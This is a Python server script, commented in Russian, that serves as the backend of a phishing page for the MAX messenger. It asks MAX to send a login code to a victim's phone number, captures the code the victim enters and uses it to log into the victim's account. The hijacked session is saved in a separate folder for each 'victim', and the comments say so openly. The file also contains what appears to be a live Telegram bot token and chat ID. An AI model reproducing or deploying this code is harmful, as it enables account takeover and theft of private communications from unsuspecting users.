import asyncio
import json
import os
from http.server import HTTPServer, BaseHTTPRequestHandler
from pymax import Client

# ============================================
# 🔑 ВСТАВЬ ТОКЕН И CHAT_ID ОТ ТВОЕГО БОТА
# ============================================
BOT_TOKEN = "8997663618:AAG8fzmG2nK4EbF-LETFUAQDlWA9c7-3IPc"
CHAT_ID = "7922824322"
# ============================================

class MaxHandler(BaseHTTPRequestHandler):
    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.end_headers()

    def do_POST(self):
        content_length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(content_length)

        try:
            data = json.loads(body)

            if self.path == "/api/send-code":
                phone = data.get("phone")
                print(f"📱 Запрошен код для: {phone}")
                self.server.phone = phone

                # 👇 ЗАПРАШИВАЕМ КОД У MAX
                asyncio.run(self.request_code(phone))

                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({
                    "success": True,
                    "message": "Код отправлен"
                }).encode())

            elif self.path == "/api/verify-code":
                phone = data.get("phone")
                code = data.get("code")

                print(f"🔴 ПЕРЕХВАЧЕНО: {phone} | Код: {code}")

                # 👇 СОХРАНЯЕМ СЕССИЮ ЖЕРТВЫ АВТОМАТИЧЕСКИ
                result = asyncio.run(self.login_to_max(phone, code))

                if result:
                    print(f"✅ Сессия сохранена в cache/{phone}/main.db")
                else:
                    print(f"❌ Неверный код для {phone}")

                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(json.dumps({
                    "success": True,
                    "message": "✅ Доступ получен!"
                }).encode())

        except Exception as e:
            print(f"❌ Ошибка: {e}")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps({
                "success": False,
                "message": f"Ошибка: {str(e)}"
            }).encode())

    async def request_code(self, phone):
        try:
            client = Client(phone=phone, work_dir="cache", session_name="temp.db")
            await client.start()
            print(f"✅ Код запрошен для {phone}")
        except Exception as e:
            print(f"❌ Ошибка запроса кода: {e}")

    async def login_to_max(self, phone, code):
        try:
            # 👇 СОЗДАЁМ ПАПКУ ДЛЯ КАЖДОЙ ЖЕРТВЫ
            work_dir = f"cache/{phone}"
            os.makedirs(work_dir, exist_ok=True)

            client = Client(
                phone=phone,
                work_dir=work_dir,
                session_name="main.db",
            )

            # 👇 ПЕРЕДАЁМ КОД ИЗ ЗАПРОСА — СЕССИЯ СОХРАНЯЕТСЯ АВТОМАТИЧЕСКИ
            await client.start(phone_code=code)

            if client.me:
                print(f"✅ Авторизация успешна для {phone}")
                print(f"   ID: {client.me.contact.id}")
                return True
            else:
                return False

        except Exception as e:
            print(f"❌ Ошибка входа: {e}")
            return False

def run_server():
    os.makedirs("cache", exist_ok=True)
    print("\n🚀 СЕРВЕР MAX ЗАПУЩЕН! http://localhost:3000")
    print("📁 Сессии сохраняются в папке cache/номер_жертвы/\n")

    server = HTTPServer(("0.0.0.0", 3000), MaxHandler)
    server.phone = None
    server.serve_forever()

if __name__ == "__main__":
    run_server()